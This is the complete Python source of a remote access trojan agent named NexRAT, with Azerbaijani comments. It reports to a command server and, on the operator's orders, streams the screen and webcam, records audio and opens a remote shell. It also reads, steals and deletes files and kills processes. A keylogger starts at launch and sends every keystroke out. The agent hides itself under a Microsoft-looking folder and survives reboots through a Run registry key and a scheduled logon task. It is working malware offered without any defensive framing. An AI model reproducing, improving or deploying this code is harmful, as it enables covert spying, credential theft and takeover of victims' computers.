#!/usr/bin/env python3
"""NexRAT agent - servere qosulur, emrleri icra edir."""
import base64
import getpass
import hashlib
import io
import os
import platform
import shutil
import socket
import subprocess
import sys
import threading
import time
import uuid
import wave

import socketio

try:
    from config import AGENT_KEY, KEYLOG_FLUSH, RECONNECT_DELAY, SERVER_URL
except ImportError:
    SERVER_URL, AGENT_KEY, RECONNECT_DELAY, KEYLOG_FLUSH = (
        "http://127.0.0.1:8000", "CHANGE-THIS-AGENT-KEY", 10, 5)

try:
    import mss
    from PIL import Image
except ImportError:
    mss = Image = None

try:
    import cv2
except ImportError:
    cv2 = None

try:
    import numpy as np
    import sounddevice as sd
except ImportError:
    np = sd = None

try:
    import psutil
except ImportError:
    psutil = None

try:
    from pynput import keyboard
except ImportError:
    keyboard = None

NS = "/agent"
sio = socketio.Client(reconnection=True, reconnection_delay=RECONNECT_DELAY,
                      request_timeout=30, logger=False, engineio_logger=False)

HWID = hashlib.sha256(
    f"{uuid.getnode()}-{socket.gethostname()}-{platform.machine()}".encode()
).hexdigest()[:32]

streams = {}
upload = {"fh": None}
shell_proc = None
START = time.time()


# ------------------------------ emit ------------------------------
def result(cid, ok=True, data=None, error=None, cmd=None):
    p = {"hwid": HWID, "cmd_id": cid, "ok": ok, "cmd": cmd}
    if data is not None:
        p["data"] = data
    if error:
        p["error"] = error
    try:
        sio.emit("result", p, namespace=NS)
    except Exception:
        pass


def frame_emit(kind):
    def _e(b64):
        try:
            sio.emit("frame", {"hwid": HWID, "kind": kind, "data": b64}, namespace=NS)
        except Exception:
            pass
    return _e


# ----------------------------- sysinfo ----------------------------
def _admin():
    try:
        if os.name == "nt":
            import ctypes
            return bool(ctypes.windll.shell32.IsUserAnAdmin())
        return os.geteuid() == 0
    except Exception:
        return False


def do_sysinfo(args, cid):
    d = {
        "Hostname": socket.gethostname(),
        "Istifadeci": getpass.getuser(),
        "OS": f"{platform.system()} {platform.release()}",
        "Arxitektura": platform.machine(),
        "Python": platform.python_version(),
        "Admin": "Beli" if _admin() else "Xeyr",
        "Uptime (agent)": f"{int(time.time() - START)} s",
    }
    if psutil:
        d["CPU"] = f"{psutil.cpu_count(logical=True)} nuve / {psutil.cpu_percent(1)}%"
        vm = psutil.virtual_memory()
        d["RAM"] = f"{vm.used // 1048576} / {vm.total // 1048576} MB"
    result(cid, True, d, cmd="sysinfo")


# ------------------------------ ekran -----------------------------
def _encode(img, quality=70, max_width=None):
    if max_width and img.width > max_width:
        r = max_width / img.width
        img = img.resize((max_width, int(img.height * r)), Image.BILINEAR)
    buf = io.BytesIO()
    img.save(buf, "JPEG", quality=quality, optimize=True)
    return base64.b64encode(buf.getvalue()).decode()


class ScreenStream(threading.Thread):
    def __init__(self, fps=5, quality=60, max_width=1280):
        super().__init__(daemon=True)
        self.fps, self.quality, self.max_width = max(1, int(fps)), int(quality), int(max_width)
        self._stop = threading.Event()
        self.emit = frame_emit("screen")

    def stop(self):
        self._stop.set()

    def run(self):
        if not mss:
            return
        with mss.mss() as sct:
            while not self._stop.is_set():
                t0 = time.time()
                raw = sct.grab(sct.monitors[1])
                self.emit(_encode(Image.frombytes("RGB", raw.size, raw.rgb),
                                  self.quality, self.max_width))
                time.sleep(max(0.0, 1.0 / self.fps - (time.time() - t0)))


def do_screenshot(args, cid):
    if not mss:
        return result(cid, False, error="mss yoxdur")
    with mss.mss() as sct:
        raw = sct.grab(sct.monitors[1])
        img = Image.frombytes("RGB", raw.size, raw.rgb)
    result(cid, True, _encode(img, args.get("quality", 85)), cmd="screenshot")


# ----------------------------- kamera -----------------------------
class CamStream(threading.Thread):
    def __init__(self, fps=8, quality=65, index=0):
        super().__init__(daemon=True)
        self.fps, self.quality, self.index = max(1, int(fps)), int(quality), int(index)
        self._stop = threading.Event()
        self.emit = frame_emit("cam")

    def stop(self):
        self._stop.set()

    def run(self):
        if not cv2:
            return
        cap = cv2.VideoCapture(self.index)
        while not self._stop.is_set():
            t0 = time.time()
            ok, fr = cap.read()
            if ok:
                ok, buf = cv2.imencode(".jpg", fr, [cv2.IMWRITE_JPEG_QUALITY, self.quality])
                if ok:
                    self.emit(base64.b64encode(buf.tobytes()).decode())
            time.sleep(max(0.0, 1.0 / self.fps - (time.time() - t0)))
        cap.release()


def do_webcam(args, cid):
    if not cv2:
        return result(cid, False, error="opencv yoxdur")
    cap = cv2.VideoCapture(args.get("index", 0))
    try:
        ok, fr = cap.read()
        if not ok:
            return result(cid, False, error="Kamera oxunmadi")
        ok, buf = cv2.imencode(".jpg", fr, [cv2.IMWRITE_JPEG_QUALITY, 75])
        result(cid, True, base64.b64encode(buf.tobytes()).decode(), cmd="webcam_shot")
    finally:
        cap.release()


# ----------------------------- stream -----------------------------
def do_stream_start(args, cid):
    kind = args.get("kind", "screen")
    old = streams.pop(kind, None)
    if old:
        old.stop()
    th = (ScreenStream(args.get("fps", 5), args.get("quality", 60), args.get("max_width", 1280))
          if kind == "screen" else
          CamStream(args.get("fps", 8), args.get("quality", 65), args.get("index", 0)))
    streams[kind] = th
    th.start()
    result(cid, True, "started", cmd="stream_start")


def do_stream_stop(args, cid):
    th = streams.pop(args.get("kind", "screen"), None)
    if th:
        th.stop()
    result(cid, True, "stopped", cmd="stream_stop")


# ----------------------------- audio ------------------------------
def do_audio(args, cid):
    if not sd:
        return result(cid, False, error="sounddevice yoxdur")
    sec = max(1, min(120, int(args.get("seconds", 10))))
    data = sd.rec(int(sec * 44100), samplerate=44100, channels=1, dtype="int16")
    sd.wait()
    buf = io.BytesIO()
    with wave.open(buf, "wb") as wf:
        wf.setnchannels(1); wf.setsampwidth(2); wf.setframerate(44100)
        wf.writeframes(data.tobytes())
    result(cid, True, base64.b64encode(buf.getvalue()).decode(), cmd="audio_record")


# ---------------------------- keylogger ---------------------------
class Keylogger(threading.Thread):
    def __init__(self, interval):
        super().__init__(daemon=True)
        self.interval = interval
        self.buf, self.lock, self._stop = [], threading.Lock(), threading.Event()
        self.lst = None

    def _push(self, t):
        with self.lock:
            self.buf.append(t)

    def _press(self, k):
        try:
            if hasattr(k, "char") and k.char:
                self._push(k.char)
            elif k == keyboard.Key.space:
                self._push(" ")
            elif k == keyboard.Key.enter:
                self._push("\n")
            elif k == keyboard.Key.backspace:
                self._push("[<]")
            else:
                self._push(f"[{getattr(k, 'name', k)}]")
        except Exception:
            pass

    def run(self):
        if not keyboard:
            return
        self.lst = keyboard.Listener(on_press=self._press)
        self.lst.start()
        while not self._stop.is_set():
            time.sleep(self.interval)
            with self.lock:
                chunk = "".join(self.buf); self.buf.clear()
            if chunk:
                try:
                    sio.emit("keylog", {"hwid": HWID, "text": chunk}, namespace=NS)
                except Exception:
                    pass

    def stop(self):
        self._stop.set()
        if self.lst:
            self.lst.stop()


# ----------------------------- fayllar ----------------------------
def _fmt(ts):
    return time.strftime("%Y-%m-%d %H:%M", time.localtime(ts))


def do_ls(args, cid):
    path = args.get("path", "::drives")
    try:
        if path in ("::drives", ""):
            if os.name != "nt":
                path = "/"
            else:
                import string
                from ctypes import windll
                mask = windll.kernel32.GetLogicalDrives()
                return result(cid, True, [
                    {"name": f"{l}:\\", "dir": True, "size": 0, "mtime": ""}
                    for i, l in enumerate(string.ascii_uppercase) if mask & (1 << i)], cmd="ls")
        path = os.path.expandvars(os.path.expanduser(path))
        items = []
        with os.scandir(path) as it:
            for e in it:
                try:
                    st = e.stat()
                    items.append({"name": e.name, "dir": e.is_dir(),
                                  "size": 0 if e.is_dir() else st.st_size,
                                  "mtime": _fmt(st.st_mtime)})
                except OSError:
                    continue
        items.sort(key=lambda x: (not x["dir"], x["name"].lower()))
        result(cid, True, items, cmd="ls")
    except Exception as e:
        result(cid, False, error=str(e), cmd="ls")


def do_rm(args, cid):
    try:
        p = args["path"]
        if os.path.isdir(p) and not os.path.islink(p):
            shutil.rmtree(p, ignore_errors=True)
        else:
            os.remove(p)
        result(cid, True, "ok", cmd="rm")
    except Exception as e:
        result(cid, False, error=str(e), cmd="rm")


def do_mkdir(args, cid):
    try:
        os.makedirs(args["path"], exist_ok=True)
        result(cid, True, "ok", cmd="mkdir")
    except Exception as e:
        result(cid, False, error=str(e), cmd="mkdir")


def do_download(args, cid):
    try:
        with open(args["path"], "rb") as f:
            while True:
                b = f.read(512 * 1024)
                if not b:
                    break
                sio.emit("file_chunk", {"cmd_id": cid, "hwid": HWID,
                                        "data": base64.b64encode(b).decode()}, namespace=NS)
        sio.emit("file_chunk", {"cmd_id": cid, "hwid": HWID, "done": True}, namespace=NS)
        result(cid, True, "done", cmd="download")
    except Exception as e:
        sio.emit("file_chunk", {"cmd_id": cid, "hwid": HWID, "done": True}, namespace=NS)
        result(cid, False, error=str(e), cmd="download")


def do_upload_start(args, cid):
    try:
        upload["fh"] = open(args["path"], "wb")
        result(cid, True, "ready", cmd="upload_start")
    except Exception as e:
        result(cid, False, error=str(e), cmd="upload_start")


def do_upload_end(args, cid):
    try:
        if upload.get("fh"):
            upload["fh"].close()
        upload["fh"] = None
        result(cid, True, "ok", cmd="upload_end")
    except Exception as e:
        result(cid, False, error=str(e), cmd="upload_end")


# ----------------------------- proses -----------------------------
def do_procs(args, cid):
    if not psutil:
        return result(cid, False, error="psutil yoxdur")
    out = []
    for p in psutil.process_iter(["pid", "name", "cpu_percent", "memory_info"]):
        try:
            out.append({"pid": p.info["pid"], "name": p.info["name"] or "?",
                        "cpu": round(p.info["cpu_percent"] or 0, 1),
                        "mem": p.info["memory_info"].rss // 1048576})
        except Exception:
            continue
    out.sort(key=lambda x: x["mem"], reverse=True)
    result(cid, True, out[:300], cmd="procs")


def do_kill(args, cid):
    try:
        psutil.Process(int(args["pid"])).kill()
        result(cid, True, True, cmd="kill")
    except Exception as e:
        result(cid, False, error=str(e), cmd="kill")


# ----------------------------- sistem -----------------------------
def do_msgbox(args, cid):
    t = args.get("text", "")
    if os.name == "nt":
        import ctypes
        ctypes.windll.user32.MessageBoxW(0, t, "NexRAT", 0x40)
    else:
        subprocess.Popen(["xmessage", t])
    result(cid, True, "ok", cmd="msgbox")


def do_power(args, cid, flag):
    subprocess.Popen(f"shutdown {flag} /t 3", shell=True)
    result(cid, True, "ok", cmd="power")


def _self():
    return sys.executable if getattr(sys, "frozen", False) else os.path.abspath(sys.argv[0])


def _target():
    base = os.environ.get("APPDATA") or os.path.expanduser("~")
    folder = os.path.join(base, "Microsoft", "WindowsServices")
    os.makedirs(folder, exist_ok=True)
    return os.path.join(folder, "NexHost.exe")


def do_persist(args, cid):
    try:
        t = _target()
        if os.path.abspath(_self()) != os.path.abspath(t):
            shutil.copy2(_self(), t)
        subprocess.run(["reg", "add", r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
                        "/v", "NexHost", "/t", "REG_SZ", "/d", f'"{t}"', "/f"],
                       capture_output=True, shell=True)
        subprocess.run(["schtasks", "/Create", "/F", "/SC", "ONLOGON", "/TN", "NexHost",
                        "/TR", f'"{t}"'], capture_output=True, shell=True)
        result(cid, True, True, cmd="persist")
    except Exception as e:
        result(cid, False, error=str(e), cmd="persist")


def do_uninstall(args, cid):
    try:
        subprocess.run(["reg", "delete", r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
                        "/v", "NexHost", "/f"], capture_output=True, shell=True)
        subprocess.run(["schtasks", "/Delete", "/F", "/TN", "NexHost"],
                       capture_output=True, shell=True)
        result(cid, True, "ok", cmd="uninstall")
        time.sleep(1)
        os._exit(0)
    except Exception as e:
        result(cid, False, error=str(e), cmd="uninstall")


def do_elevate(args, cid):
    if os.name != "nt":
        return result(cid, False, error="Yalniz Windows")
    import ctypes
    ctypes.windll.shell32.ShellExecuteW(None, "runas", _self(), "", os.getcwd(), 1)
    result(cid, True, "ok", cmd="elevate")


# ------------------------------ shell -----------------------------
def _shell_out(line):
    try:
        sio.emit("result", {"hwid": HWID, "cmd_id": "", "ok": True,
                            "cmd": "shell_out", "data": line}, namespace=NS)
    except Exception:
        pass


def do_shell_start(args, cid):
    global shell_proc
    if shell_proc and shell_proc.poll() is None:
        return result(cid, True, "already", cmd="shell_start")
    args_ = ["cmd.exe", "/Q", "/K", "chcp 65001>nul"] if os.name == "nt" else ["/bin/bash", "-i"]
    shell_proc = subprocess.Popen(args_, stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                                  stderr=subprocess.STDOUT, bufsize=1, universal_newlines=True,
                                  encoding="utf-8", errors="replace")
    threading.Thread(target=lambda: [ _shell_out(l) for l in shell_proc.stdout ], daemon=True).start()
    time.sleep(0.6)
    result(cid, True, "ready", cmd="shell_start")


def do_shell_run(args, cid):
    global shell_proc
    if not shell_proc or shell_proc.poll() is not None:
        do_shell_start({}, cid)
    shell_proc.stdin.write(args["line"] + "\n")
    shell_proc.stdin.flush()
    result(cid, True, "sent", cmd="shell_run")


# ---------------------------- dispatcher --------------------------
COMMANDS = {
    "sysinfo": do_sysinfo, "screenshot": do_screenshot,
    "stream_start": do_stream_start, "stream_stop": do_stream_stop,
    "webcam_shot": do_webcam, "audio_record": do_audio,
    "ls": do_ls, "rm": do_rm, "mkdir": do_mkdir,
    "download": do_download, "upload_start": do_upload_start, "upload_end": do_upload_end,
    "procs": do_procs, "kill": do_kill, "msgbox": do_msgbox,
    "reboot": lambda a, c: do_power(a, c, "/r"),
    "shutdown": lambda a, c: do_power(a, c, "/s"),
    "persist": do_persist, "uninstall": do_uninstall, "elevate": do_elevate,
    "shell_start": do_shell_start, "shell_run": do_shell_run,
}


# ------------------------------ socket ----------------------------
@sio.on("connect", namespace=NS)
def on_connect():
    sio.emit("register", {"hwid": HWID, "hostname": socket.gethostname(),
                          "username": getpass.getuser(),
                          "os": f"{platform.system()} {platform.release()}",
                          "arch": platform.machine()}, namespace=NS)


@sio.on("cmd", namespace=NS)
def on_cmd(data):
    cmd, a, cid = data.get("cmd"), data.get("args") or {}, data.get("cmd_id")
    fn = COMMANDS.get(cmd)
    if not fn:
        return result(cid, False, error=f"Naməlum əmr: {cmd}", cmd=cmd)
    try:
        fn(a, cid)
    except Exception as e:
        result(cid, False, error=str(e), cmd=cmd)


@sio.on("upload_chunk", namespace=NS)
def on_chunk(data):
    if upload.get("fh"):
        try:
            upload["fh"].write(base64.b64decode(data["data"]))
        except Exception:
            pass


@sio.event(namespace=NS)
def disconnect():
    for k in list(streams):
        streams.pop(k).stop()


# ------------------------------- main -----------------------------
def main():
    Keylogger(KEYLOG_FLUSH).start()
    while True:
        try:
            sio.connect(SERVER_URL, auth={"key": AGENT_KEY}, namespaces=[NS],
                        transports=["websocket"])
            sio.wait()
        except Exception:
            pass
        time.sleep(RECONNECT_DELAY)


if __name__ == "__main__":
    main()